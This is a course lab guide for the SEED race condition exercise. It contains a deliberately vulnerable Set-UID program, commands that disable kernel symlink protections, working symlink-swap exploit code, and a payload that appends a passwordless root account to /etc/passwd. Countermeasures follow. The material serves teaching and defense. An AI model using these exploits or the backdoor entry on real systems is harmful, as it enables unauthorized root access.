# SEED Labs: Race Condition Vulnerability Lab Guide
**Course Reference:** Software Security / Computer & Internet Security (SEED Labs)  
**Lab Document:** [SW_Race_Condition.pdf](file:///c:/Users/HabiburRahmanShalin/workstation/shaleen/iit/cyber_security/class-contents/lab-contents/SW_Race_Condition.pdf)  
**Lab Workspace:** [race-condition-lab](file:///c:/Users/HabiburRahmanShalin/workstation/shaleen/iit/cyber_security/class-contents/lab-contents/race-condition-lab)  
**Target Environment:** SEED Ubuntu 20.04 VM  

---

## Table of Contents
1. [📋 Quick Copy Command Cheatsheet (Ubuntu 20.04)](#-quick-copy-command-cheatsheet-ubuntu-2004)
2. [Overview & Core Security Theory](#1-overview--core-security-theory)
3. [Environment Setup & Turning Off Countermeasures](#2-environment-setup--turning-off-countermeasures)
4. [The Target Vulnerable Program (`vulp.c`)](#3-the-target-vulnerable-program-vulpc)
5. [Task 1: Choosing Our Target (`/etc/passwd`)](#4-task-1-choosing-our-target-etcpasswd)
6. [Task 2: Launching the Race Condition Attack](#5-task-2-launching-the-race-condition-attack)
   - [Task 2.A: Simulating a Slow Machine](#task-2a-simulating-a-slow-machine)
   - [Task 2.B: The Real Attack (Non-Atomic Unlink/Symlink)](#task-2b-the-real-attack-non-atomic-unlinksymlink)
   - [Task 2.C: An Improved Attack Method (Atomic Swap with `renameat2`)](#task-2c-an-improved-attack-method-atomic-swap-with-renameat2)
7. [Task 3: Countermeasures](#6-task-3-countermeasures)
   - [Task 3.A: Applying the Principle of Least Privilege](#task-3a-applying-the-principle-of-least-privilege)
   - [Task 3.B: Using Ubuntu's Built-in Protection Scheme](#task-3b-using-ubuntus-built-in-protection-scheme)
   - [Task 3.C: Alternative Defense — Atomic Operations & Inode Checks](#task-3c-alternative-defense--atomic-operations--inode-checks)
8. [Lab Report Summary & Question Answers](#7-lab-report-summary--question-answers)
9. [Automated Verification Harness & Makefile](#8-automated-verification-harness--makefile)

---

## 📋 Quick Copy Command Cheatsheet (Ubuntu 20.04)

> [!TIP]
> Hover over any code block and click the **Copy** button in the top-right corner to copy commands directly to your clipboard.

### 1. Initial Setup & Disable Protections
```bash
sudo cp /etc/passwd /etc/passwd.bak && sudo sysctl -w fs.protected_symlinks=0 && sudo sysctl -w fs.protected_regular=0
```

### 2. Compile All Lab Targets
```bash
cd ~/cyber_security/class-contents/lab-contents/race-condition-lab && make all
```

### 3. Task 1 Verification
```bash
sudo bash -c 'echo "test:U6aMy0wojraho:0:0:test:/root:/bin/bash" >> /etc/passwd' && tail -n 1 /etc/passwd
```

### 4. Task 2.C Launch (Atomic Race)
*Terminal 1:*
```bash
./attack_atomic
```
*Terminal 2:*
```bash
./target_run.sh
```

### 5. Task 3.B Re-enable Ubuntu 20.04 Protections & Cleanup
```bash
sudo sysctl -w fs.protected_symlinks=1 && sudo sysctl -w fs.protected_regular=1 && sudo cp /etc/passwd.bak /etc/passwd
```

---

## 1. Overview & Core Security Theory

### What is a Race Condition?
A **race condition** occurs when multiple concurrently executing processes or threads access and manipulate shared resources (such as files, memory, or sockets), and the final outcome of the execution depends strictly on the timing or scheduling order in which the operations occur.

If a privileged program (such as a root-owned `Set-UID` binary) suffers from a race condition, an unprivileged user can run an exploit program concurrently to "race" against it, altering the resource state at a critical moment to force the privileged program to perform unintended actions (e.g., writing root accounts into `/etc/passwd`).

### The TOCTOU Flaw (Time-of-Check to Time-of-Use)
In Unix-like systems, operations on file systems are often split into distinct system calls:
1. **Time of Check (TOC):** The program checks if an operation is permitted (e.g., using `access()`).
2. **Time of Use (TOU):** The program actually accesses or opens the file (e.g., using `fopen()` or `open()`).

```
Process A (Set-UID root):   [ access("/tmp/XYZ") ] -------- TIME WINDOW --------> [ fopen("/tmp/XYZ") ]
                                     │                                                      │
                                Check passes                                           Opens file
                                     │                                                      │
Process B (Attacker):               └──> [ Swaps /tmp/XYZ -> /etc/passwd ] ────────────────┘
```

Because `access()` and `fopen()` are **not atomic**, a time window exists between the two calls. If an attacker changes the file entity bound to the path `/tmp/XYZ` during this window, the check was evaluated on the original harmless file, but the write takes place on the target system file.

### Real UID vs. Effective UID in Set-UID Programs
* **Real UID (RUID):** Identifies who launched the process (e.g., the regular user `seed`, UID 1000).
* **Effective UID (EUID):** Determines the process's access permissions. When a Set-UID root binary runs, its EUID is `0` (`root`), giving it root-level write permissions across the filesystem.
* **The Flaw of `access()`:** The `access()` system call deliberately checks permissions against the **Real UID** (`RUID`). However, when `fopen()` subsequently executes, the kernel evaluates permissions against the **Effective UID** (`EUID = 0`). The programmer assumed that checking with `access()` made `fopen()` safe, creating the TOCTOU window.

---

## 2. Environment Setup & Turning Off Countermeasures

On Ubuntu 20.04 (SEED VM default), kernel-level protections against symlink attacks (`fs.protected_symlinks`) and regular file writes in sticky directories (`fs.protected_regular`) are enabled by default. We must temporarily disable these protections as specified in Section 2.1 of the lab manual.

### Step 1: Backup `/etc/passwd`
> [!IMPORTANT]
> Always preserve a clean backup of `/etc/passwd`. If a test corrupts it, you can instantly restore it.

**Command:**
```bash
sudo cp /etc/passwd /etc/passwd.bak
```

**Verification:**
```bash
ls -l /etc/passwd.bak
```
**Expected Output:**
```text
-rw-r--r-- 1 root root ... /etc/passwd.bak
```

---

### Step 2: Disable Kernel Symlink & Regular Protections (Ubuntu 20.04)

**Command:**
```bash
sudo sysctl -w fs.protected_symlinks=0
sudo sysctl -w fs.protected_regular=0
```

**Expected Output:**
```text
fs.protected_symlinks = 0
fs.protected_regular = 0
```

---

### Step 3: Verify Countermeasures Status

**Command:**
```bash
sysctl fs.protected_symlinks fs.protected_regular
```

**Expected Output:**
```text
fs.protected_symlinks = 0
fs.protected_regular = 0
```

---

## 3. The Target Vulnerable Program (`vulp.c`)

### Source Code: `vulp.c`
As provided in Listing 1 of the lab manual, save this source code as `vulp.c`:

```c
/* vulp.c */
#include <stdio.h>
#include <unistd.h>
#include <string.h>

int main()
{
    char * fn = "/tmp/XYZ";
    char buffer[60];
    FILE *fp;

    /* Get user input from standard input */
    scanf("%50s", buffer);

    if (!access(fn, W_OK)) {             /* [CHECK] Evaluated with Real UID (seed) */
        fp = fopen(fn, "a+");          /* [USE]   Evaluated with Effective UID (root) */
        fwrite("\n", sizeof(char), 1, fp);
        fwrite(buffer, sizeof(char), strlen(buffer), fp);
        fclose(fp);
    }
    else {
        printf("No permission \n");
    }

    return 0;
}
```

### Compilation & Set-UID Permissions

**Command:**
```bash
gcc vulp.c -o vulp
sudo chown root vulp
sudo chmod 4755 vulp
```

**Verification Command:**
```bash
ls -l vulp
```

**Expected Output:**
```text
-rwsr-xr-x 1 root root ... vulp
```
*(The `s` in `-rwsr-xr-x` confirms root Set-UID execution).*

---

## 4. Task 1: Choosing Our Target (`/etc/passwd`)

### Understanding `/etc/passwd` Structure
In Unix/Linux, user accounts are recorded in `/etc/passwd`. Each record contains 7 colon-separated fields:
```text
username:password:UID:GID:gecos:home_directory:shell
```
Example (`root`):
```text
root:x:0:0:root:/root:/bin/bash
```

Key observations:
1. **User ID (UID) = 0:** Privilege is granted by having `UID = 0`, regardless of the account name. Any user with UID `0` has full root privileges.
2. **Password Field (`x` vs. Hash):** An `x` tells the OS to check `/etc/shadow`. However, if a valid password hash is entered directly into `/etc/passwd`, Linux authenticates directly against it without consulting `/etc/shadow`.

### The Magic Hash (`U6aMy0wojraho`)
The Ubuntu Live CD hash `U6aMy0wojraho` corresponds to an **empty password** (the 6th character is zero `0`, not the letter O). Hitting Enter logs in directly.

Our crafted root user payload:
```text
test:U6aMy0wojraho:0:0:test:/root:/bin/bash
```

---

### Step-by-Step Manual Verification

#### 1. Manually append test entry to `/etc/passwd`:
**Command:**
```bash
sudo bash -c 'echo "test:U6aMy0wojraho:0:0:test:/root:/bin/bash" >> /etc/passwd'
```

#### 2. Verify that the entry was appended:
**Command:**
```bash
tail -n 1 /etc/passwd
```
**Expected Output:**
```text
test:U6aMy0wojraho:0:0:test:/root:/bin/bash
```

#### 3. Switch user to `test`:
**Command:**
```bash
su test
```
*(When prompted for password, press the **Enter** key).*

#### 4. Verify root privileges:
**Command:**
```bash
id
```
**Expected Output:**
```text
uid=0(root) gid=0(root) groups=0(root)
```

#### 5. Exit the test root shell:
**Command:**
```bash
exit
```

#### 6. Restore clean `/etc/passwd` before proceeding:
**Command:**
```bash
sudo cp /etc/passwd.bak /etc/passwd
```

---

## 5. Task 2: Launching the Race Condition Attack

---

### Task 2.A: Simulating a Slow Machine

To clearly observe the TOCTOU time window, we simulate a slow machine by inserting `sleep(10)` between `access()` and `fopen()`.

#### 1. Source Code: `vulp_sleep.c`
```c
/* vulp_sleep.c */
#include <stdio.h>
#include <unistd.h>
#include <string.h>

int main()
{
    char * fn = "/tmp/XYZ";
    char buffer[60];
    FILE *fp;

    scanf("%50s", buffer);

    if (!access(fn, W_OK)) {
        /* ARTIFICIAL SLOWDOWN: 10-second time window */
        sleep(10);

        fp = fopen(fn, "a+");
        fwrite("\n", sizeof(char), 1, fp);
        fwrite(buffer, sizeof(char), strlen(buffer), fp);
        fclose(fp);
    }
    else {
        printf("No permission \n");
    }

    return 0;
}
```

#### 2. Compile and assign Set-UID permissions:
**Command:**
```bash
gcc vulp_sleep.c -o vulp_sleep
sudo chown root vulp_sleep
sudo chmod 4755 vulp_sleep
```

#### 3. Symlink Demonstration (Section 4.1):
**Command:**
```bash
ln -sf /dev/null /tmp/XYZ
ls -ld /tmp/XYZ
```
**Expected Output:**
```text
lrwxrwxrwx 1 seed seed 9 ... /tmp/XYZ -> /dev/null
```

---

#### 4. Step-by-Step Manual Exploitation

##### Step A: Prepare initial harmless file owned by `seed`:
**Command:**
```bash
ln -sf /dev/null /tmp/XYZ
```

##### Step B: In Terminal 1, execute `vulp_sleep`:
**Command:**
```bash
./vulp_sleep
```
When prompted for input, paste the payload and press **Enter**:
```text
test:U6aMy0wojraho:0:0:test:/root:/bin/bash
```
*(The program passes `access()` and pauses inside `sleep(10)`).*

##### Step C: In Terminal 2, switch the symlink to `/etc/passwd` during the 10-second sleep:
**Command:**
```bash
ln -sf /etc/passwd /tmp/XYZ
```

##### Step D: Verify modification in `/etc/passwd`:
**Command:**
```bash
tail -n 2 /etc/passwd
```
**Expected Output:**
```text
test:U6aMy0wojraho:0:0:test:/root:/bin/bash
```

##### Step E: Clean up before Task 2.B:
**Command:**
```bash
sudo cp /etc/passwd.bak /etc/passwd
rm -f /tmp/XYZ
```

---

### Task 2.B: The Real Attack (Non-Atomic Unlink/Symlink)

In production environments, there is no `sleep()`. The time window between `access()` and `fopen()` is measured in microseconds. The attack runs in a continuous loop in parallel with the victim process.

Ensure the program `vulp` **does not** contain `sleep()`.

#### 1. Attacker Program (`attack_basic.c`)
```c
/* attack_basic.c */
#include <stdio.h>
#include <unistd.h>

int main()
{
    while (1) {
        unlink("/tmp/XYZ");
        symlink("/dev/null", "/tmp/XYZ");
        usleep(100);

        unlink("/tmp/XYZ");
        symlink("/etc/passwd", "/tmp/XYZ");
        usleep(100);
    }
    return 0;
}
```

**Compile:**
```bash
gcc attack_basic.c -o attack_basic
```

#### 2. Victim Automation Loop Script (`target_run.sh`)
```bash
#!/bin/bash
# target_run.sh

CHECK_FILE="ls -l /etc/passwd"
old=$($CHECK_FILE)
new=$($CHECK_FILE)

while [ "$old" == "$new" ]
do
    echo "test:U6aMy0wojraho:0:0:test:/root:/bin/bash" | ./vulp
    new=$($CHECK_FILE)
done

echo "STOP... The passwd file has been changed"
```

**Make executable:**
```bash
chmod +x target_run.sh
```

---

#### 3. Execution & Sticky Bit Deadlock Observation

##### Start the processes in two terminals:
* **Terminal 1:**
  ```bash
  ./attack_basic
  ```
* **Terminal 2:**
  ```bash
  ./target_run.sh
  ```

##### Observed Problem:
After some iterations, `target_run.sh` repeatedly outputs:
```text
No permission 
No permission 
No permission 
```

##### Check ownership of `/tmp/XYZ`:
**Command:**
```bash
ls -l /tmp/XYZ
```
**Expected Output when deadlocked:**
```text
-rw-r--r-- 1 root root ... /tmp/XYZ
```

**Why this happens:**
`/tmp` in Ubuntu has the **sticky bit** enabled (`chmod +t`), meaning only the owner of a file or root can delete/unlink it. When `attack_basic` calls `unlink("/tmp/XYZ")`, if context switching occurs immediately, `vulp` calls `fopen("/tmp/XYZ", "a+")`. Because `/tmp/XYZ` does not exist at that exact millisecond, `fopen()` creates a new regular file owned by **root**.

Once `/tmp/XYZ` is owned by `root`, the attacker program (running as normal user `seed`) can no longer `unlink()` or replace it.

To manually clear the deadlock and continue:
```bash
sudo rm -f /tmp/XYZ
```

---

### Task 2.C: An Improved Attack Method (Atomic Swap with `renameat2`)

To eliminate the race condition inside the attack program, we swap symbolic links **atomically** without ever leaving `/tmp/XYZ` unlinked.

Ubuntu 20.04 supports the `renameat2()` system call with the `RENAME_EXCHANGE` flag.

#### 1. Improved Attacker Program (`attack_atomic.c`)
```c
/* attack_atomic.c */
#define _GNU_SOURCE
#include <stdio.h>
#include <unistd.h>
#include <fcntl.h>
#include <linux/fs.h>

int main()
{
    unsigned int flags = RENAME_EXCHANGE;

    /* Initialize two symlinks owned by seed */
    unlink("/tmp/XYZ");
    symlink("/dev/null", "/tmp/XYZ");

    unlink("/tmp/ABC");
    symlink("/etc/passwd", "/tmp/ABC");

    while (1) {
        /* Atomically exchange /tmp/XYZ and /tmp/ABC */
        renameat2(0, "/tmp/XYZ", 0, "/tmp/ABC", flags);
        usleep(50);
    }

    return 0;
}
```

**Compile:**
```bash
gcc attack_atomic.c -o attack_atomic
```

---

#### 2. Execution Steps:

##### Step A: Clean temporary symlinks and reset `/etc/passwd`:
**Command:**
```bash
rm -f /tmp/XYZ /tmp/ABC
sudo cp /etc/passwd.bak /etc/passwd
```

##### Step B: In Terminal 1, run the atomic attacker:
**Command:**
```bash
./attack_atomic
```

##### Step C: In Terminal 2, run the target script:
**Command:**
```bash
./target_run.sh
```

##### Step D: Expected Output in Terminal 2:
```text
STOP... The passwd file has been changed
```

##### Step E: In Terminal 1, press `Ctrl+C` to stop `./attack_atomic`.

##### Step F: Verify root privileges:
**Command:**
```bash
su test
```
*(Press **Enter** at password prompt)*.

Check UID:
```bash
id
```
**Expected Output:**
```text
uid=0(root) gid=0(root) groups=0(root)
```

Exit test root shell:
```bash
exit
```

##### Step G: Clean up:
**Command:**
```bash
sudo cp /etc/passwd.bak /etc/passwd
rm -f /tmp/XYZ /tmp/ABC
```

---

## 6. Task 3: Countermeasures

---

### Task 3.A: Applying the Principle of Least Privilege

Instead of relying on `access()`, the program temporarily drops root privileges to the Real UID (`seed`) using `seteuid()` before opening the file.

#### 1. Fixed Source Code: `vulp_fixed.c`
```c
/* vulp_fixed.c */
#include <stdio.h>
#include <unistd.h>
#include <string.h>

int main()
{
    char * fn = "/tmp/XYZ";
    char buffer[60];
    FILE *fp;

    uid_t real_uid = getuid();

    scanf("%50s", buffer);

    /* Temporarily drop root privilege to Real UID (seed) */
    seteuid(real_uid);

    /* fopen now executes with seed permissions (EUID = real_uid) */
    fp = fopen(fn, "a+");
    if (fp != NULL) {
        fwrite("\n", sizeof(char), 1, fp);
        fwrite(buffer, sizeof(char), strlen(buffer), fp);
        fclose(fp);
    } else {
        printf("No permission \n");
    }

    /* Restore root privilege later if needed: */
    /* seteuid(0); */

    return 0;
}
```

#### 2. Compile and assign Set-UID permissions:
**Command:**
```bash
gcc vulp_fixed.c -o vulp_fixed
sudo chown root vulp_fixed
sudo chmod 4755 vulp_fixed
```

#### 3. Test Least Privilege Defense:
* **Terminal 1:**
  ```bash
  ./attack_atomic
  ```
* **Terminal 2:**
  ```bash
  for i in {1..200}; do echo "test:U6aMy0wojraho:0:0:test:/root:/bin/bash" | ./vulp_fixed; done
  ```

#### 4. Stop `./attack_atomic` with `Ctrl+C` in Terminal 1.

#### 5. Verify that `/etc/passwd` was NOT modified:
**Command:**
```bash
tail -n 2 /etc/passwd
```
**Observation:**
The file is untouched. Even when `/tmp/XYZ` pointed to `/etc/passwd`, `fopen()` failed with `Permission denied` because `seed` does not have write access to `/etc/passwd`.

---

### Task 3.B: Using Ubuntu 20.04 Built-in Protection Scheme

Ubuntu 20.04 includes kernel protections that restrict symlink dereferencing in sticky world-writable directories (`/tmp`).

#### 1. Re-enable Ubuntu 20.04 Protections:
**Command:**
```bash
sudo sysctl -w fs.protected_symlinks=1
sudo sysctl -w fs.protected_regular=1
```

#### 2. Verify Protection Status:
**Command:**
```bash
sysctl fs.protected_symlinks fs.protected_regular
```
**Expected Output:**
```text
fs.protected_symlinks = 1
fs.protected_regular = 1
```

#### 3. Test Protection against original vulnerable `vulp`:
* **Terminal 1:**
  ```bash
  ./attack_atomic
  ```
* **Terminal 2:**
  ```bash
  ./target_run.sh
  ```

**Observation:**
The attack loop runs indefinitely without ever modifying `/etc/passwd`. The Ubuntu 20.04 kernel blocks symlink dereference.

#### Lab Questions & Answers (Section 5.2):

**Question 1: How does this protection scheme work?**
> Under `fs.protected_symlinks = 1`, the Linux kernel restricts who can follow symbolic links in world-writable sticky directories (such as `/tmp`). According to Linux kernel security documentation, a symlink located in a sticky directory can only be followed if:
> 1. The process following the symlink owns the symlink, OR
> 2. The owner of the sticky directory owns the symlink.
>
> In our scenario:
> - `vulp` runs with EUID `0` (root).
> - The symlink `/tmp/XYZ` is owned by `seed` (UID 1000).
> - `/tmp` is owned by `root`.
>
> Condition 1 fails (follower `root` does not own symlink `seed`). Condition 2 fails (directory owner `root` does not own symlink `seed`). Consequently, the kernel refuses to follow the symlink and returns `-EACCES` (Permission denied).

**Question 2: What are the limitations of this scheme?**
> 1. **Sticky directory restriction:** The protection only applies to directories where the sticky bit (`+t`) is set (like `/tmp`). If a vulnerable application creates temporary files in custom, non-sticky shared directories (e.g., `/var/tmp/app/` or shared group directories), the kernel protection is inactive.
> 2. **Does not eliminate TOCTOU at the code level:** It does not defend against hard link attacks or file creation race conditions where the attacker races to create a file before the application. Applications must still use atomic flags (`O_CREAT | O_EXCL`) and privilege minimization (`seteuid()`).

---

### Task 3.C: Alternative Defense — Atomic Operations & Inode Checks

In addition to privilege dropping, two other POSIX mechanisms defend against TOCTOU vulnerabilities:

#### 1. Atomic File Creation (`O_CREAT | O_EXCL`)
Instead of `access()` followed by `fopen()`, instruct the kernel to perform both check and creation atomically:

```c
int fd = open(fn, O_CREAT | O_EXCL | O_WRONLY, 0644);
if (fd < 0) {
    perror("open failed");
} else {
    /* File created atomically without TOCTOU window */
    write(fd, buffer, strlen(buffer));
    close(fd);
}
```
* **Why it works:** If `fn` already exists (or points via symlink to an existing `/etc/passwd`), `open()` fails immediately with `EEXIST` at the filesystem layer.

#### 2. File Descriptor Verification (`fstat` vs `lstat`)
If the file must already exist, open it as a file descriptor and compare its device and inode (`st_dev`, `st_ino`) against `lstat()` before operating on it:

```c
struct stat st1, st2;
lstat(fn, &st1);
int fd = open(fn, O_RDWR);
fstat(fd, &st2);

if (st1.st_ino != st2.st_ino || st1.st_dev != st2.st_dev) {
    /* TOCTOU detected: Symlink was swapped between lstat and open */
    close(fd);
    exit(1);
}
```

---

## 7. Lab Report Summary & Question Answers

| Section | Core Concept Demonstrated | Key Observation / Finding |
| :--- | :--- | :--- |
| **Task 1** | Target selection in `/etc/passwd` | Password field hash bypasses `/etc/shadow`. UID 0 provides complete root access. |
| **Task 2.A** | TOCTOU timing window | Manual symlink redirection during `sleep(10)` successfully redirects privileged writes. |
| **Task 2.B** | Non-atomic race attack (`unlink` / `symlink`) | Attack suffers from a race condition itself; root ownership of `/tmp/XYZ` causes deadlock. |
| **Task 2.C** | Atomic swap attack (`renameat2`) | Eliminates window of missing file; reliably redirects `vulp` into `/etc/passwd`. |
| **Task 3.A** | Principle of Least Privilege | `seteuid(getuid())` ensures file writes occur under caller privileges, neutralizing TOCTOU. |
| **Task 3.B** | Kernel sticky symlink protection | Kernel enforces follower ownership checks on symlinks in `/tmp`, stopping traversal. |
| **Task 3.C** | Atomic filesystem flags | `O_CREAT \| O_EXCL` and inode verification prevent symlink traversal at code level. |

---

## 8. Automated Verification Harness & Makefile

All source files, automated scripts, and Makefiles are ready to run in the workspace directory:
[class-contents/lab-contents/race-condition-lab](file:///c:/Users/HabiburRahmanShalin/workstation/shaleen/iit/cyber_security/class-contents/lab-contents/race-condition-lab)

### 1. Build all binaries:
```bash
cd ~/cyber_security/class-contents/lab-contents/race-condition-lab && make all
```

### 2. Run the automated test suite:
```bash
chmod +x automate_race_condition_lab.sh && ./automate_race_condition_lab.sh
```

### 3. Clean up compiled artifacts:
```bash
make clean
```
